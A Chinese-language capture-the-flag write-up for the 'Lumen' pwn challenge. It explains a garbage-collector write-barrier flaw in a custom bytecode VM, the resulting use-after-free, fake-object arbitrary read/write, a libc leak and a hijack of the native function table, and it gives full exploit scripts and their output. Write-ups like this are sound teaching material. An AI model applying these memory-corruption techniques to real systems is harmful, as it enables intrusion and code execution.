---
title: "Lumen"
ctf: "CCB 2026"
date: 2026-12-27
category: pwn
difficulty: hard
points: 0
flag_format: "flag{...}"
author: "sai"
---

# Lumen

## Summary

题目是一个自研的 Lumen-GC 1.0 字节码虚拟机，所有握手、认证和字节码加载阶段都做了自定义加密。核心漏洞在 GC 的写屏障与数组扩容逻辑：黑色数组扩容后新缓冲区是白色对象，若 `APPEND` 的值不是堆指针，写屏障不会把数组所在页标脏，下一次 GC 会释放该缓冲区，而数组仍指向它。利用该 UAF 让新对象复用缓冲区槽位并覆写对象头，伪造 type3 对象获得任意读写，最终改写 VM 原生函数表调用 libc `open/read` 读取 flag。

## Solution

### Step 1: 协议与加密逆向

连接后服务端先发送 48 字节 hello（32 字节 nonce + `X` + `Y`）。客户端需返回 28 字节：

- `v3`（8 字节，固定传 0）
- 16 字节 auth tag（由 rodata 中 30 条记录的 mini-VM 计算）
- 4 字节 CRC32（poly `0xEDB88320`，初值 0）

校验通过后服务端返回 40 字节会话材料。利用 CRC32、SplitMix64 派生密钥、Feistel PRF 与 S 盒流密码解出完整 session，再构造 `LUM4` 程序包并计算加载 MAC。字节码格式为：

```text
"LUM4" | ver=4 | seed1(u64) | code_count(u32) | const_count(u32) | seed2(u64)
       | consts(u64 * const_count) | code(u64 * code_count)
```

每条指令打包为 `op | r1<<8 | r2<<16 | r3<<24 | imm32<<32`。这些协议细节已在 `exp/crypto.py`、`exp/loader.py`、`exp/client.py` 中实现并通过本地/远程验证。

### Step 2: GC 漏洞与任意读写

VM 寄存器值为 tagged 值，引用对象是堆内地址（堆位于 PIE+0x200000）。GC 采用标记-清扫 + 分代写屏障：

- 存活对象会变黑（`flags[9]=0`），数组/闭包对象的 `header+4` 置位表示可触发写屏障。
- 写屏障 `sub_21F0(container, value)` 只有在 `value` 是有效堆指针时才把 `container` 所在页标脏。
- 黑色容器只有所在页被标脏时，下一次 GC 才会重新扫描它并标记其当前缓冲区。

关键点在 `op14 APPEND` 的数组扩容：当 `len == cap` 时，`sub_1E20` 会分配一个新的缓冲区替换 `obj[0x18]`。如果数组在之前 GC 中已变黑，而这次 `APPEND` 的值是普通整数（非堆指针），写屏障不会标脏该数组页，新缓冲区在下次 GC 中不会被扫描而被释放。数组对象仍然保存着指向该空闲槽位的 `obj[0x18]`。

利用步骤：

1. `NEWARRAY` 创建容量 0 的数组 `A`，创建 closure `C0`，触发第一次 GC，使 `A`、`C0` 变黑。
2. `APPEND A, 1`：触发扩容到 bucket2（`cap=4`，32 字节），新缓冲区未被标脏。
3. 触发第二次 GC：新缓冲区被释放，`A` 仍指向它。
4. `NEWSTRING` 的对象分配复用该槽位得到对象 `O`。
5. 通过 `A` 的 `SETINDEX/APPEND` 覆写 `O` 的对象头：
   - `qword0 = 3`（类型改为 type3）
   - `qword2 = 0x7fffffff00000000`（`[0x14]=0x7fffffff` 作为长度上界）
   - `qword3 = base`（`[0x18]` 缓冲区指针）
6. 之后 `O` 是合法活跃对象槽位（`flags[11]=1`），类型为 type3，读写时 `[obj+0x18]` 可控，得到任意地址读/写。

### Step 3: 接管原生函数表

VM 结构体在 `0x300000`，相对堆基址偏移 `0x100000`；原生函数指针表在 `vm+0x90`（`func[0]`，原本是 tagged add）。

流程：

1. 用任意读读取 `read@got`（`0x3cf70`），泄露 libc `read` 地址，结合目标 libc（`libc6_2.39-0ubuntu8.9_amd64`，`read=0x11bd20`、`open=0x11b3f0`）算出 libc base。
2. 通过伪造对象把 `*(vm+0x90)` 改为 `open`，用 `op17 CALL` 调用 `open("/home/ctf/flag", 0, 0)`。
3. 再把 `*(vm+0x90)` 改为 `read`，调用 `read(fd, flag_buf, 0x100)`。
4. 用任意读逐 qword 打印 `flag_buf`。

远程服务使用 TLS；核心生成与驱动脚本如下（完整可运行版本见 `exp/remote_exp.py` 与 `exp/exploit.py`，在 `exp/` 目录下执行 `python3 remote_exp.py`）：

```python
#!/usr/bin/env python3
import sys, re, struct
sys.path.insert(0, '.')
from client import connect
from exploit import build_multi

HOST = 'pwn-cee96d65fb.ccb.xctf.org.cn'
PORT = 9999
READ_OFF = 0x11bd20   # libc6_2.39-0ubuntu8.9 amd64
OPEN_OFF = 0x11b3f0
PATH = b'/home/ctf/flag'

c = connect(HOST, PORT, use_ssl=True)
c.handshake()
consts, code = build_multi([PATH], READ_OFF, OPEN_OFF, dump_qwords=8)
c.send_program(consts, code, seed1=0)
out = c.read_rest(timeout=5)

vals = [int(x, 16) for x in re.findall(rb'0x[0-9a-f]{16}', out)]
fd, n = vals[0], vals[1]
data = b''.join(struct.pack('<Q', x) for x in vals[2:]).rstrip(b'\0')
if fd < 0 or n <= 0:
    raise SystemExit('failed')
print(data.decode(errors='replace'))
```

核心 VM 指令序列（`build_multi` 的构造逻辑）：

```python
a.loadk(6, 0); a.loadk(7, 1)      # tag0=1, tag3=7
a.newarr(0, 0)                     # A = NEWARRAY(cap=0)
a.newclo(1, 0, 0)                  # C0 = NEWCLOSURE(funcid=0, nfields=0)
a.gc()                             # GC#1: A/C0 变黑
a.loadk(4, 0); a.append(0, 4)      # APPEND A, 非堆指针 -> 扩容但不标脏
a.gc()                             # GC#2: 新缓冲区被释放
a.newstr(2, 4)                     # O 复用被释放槽位
# 覆写 O 对象头为 type3, bound=0x7fffffff, base=0
a.loadk(4, 3); a.setidx(0, 6, 4)
a.loadk(5, 2); a.append(0, 5)
a.loadk(4, 4); a.append(0, 4)
a.append(0, 5)
# 任意读 read@got -> R4
a.mov(3, 0); a.addi(3, 3, 0x3cf70 - 0x200000)
a.setidx(0, 7, 3); a.getidx(4, 2, 6)
# 计算 open 地址 -> R8
a.mov(5, 4); a.addi(5, 5, -0x11bd20)
a.mov(8, 5); a.addi(8, 8, 0x11b3f0)
a.loadk(5, 2)                      # R5 = 0
a.mov(15, 0); a.addi(15, 15, 0x100090)  # vm+0x90
# 改 func[0]=open，调用 open(path,0,0)
a.setidx(0, 7, 15); a.setidx(2, 6, 8)
a.call(3, 1, [13, 5, 5])
# 改 func[0]=read，调用 read(fd,buf,0x100)
a.setidx(0, 7, 15); a.setidx(2, 6, 4)
a.loadk(9, 5)
a.call(12, 1, [3, 14, 9])
```

本地验证输出：

```text
0x00007f140a511fc0   # read@got 泄露
0x0000000000000003   # open fd
0x000000000000001a   # read bytes
LOCALFLAG{test_1234567890}
```

远程输出：

```text
fd = 3, n = 0x26
flag{******************************}
```

## Flag

```
flag{******************************}
```
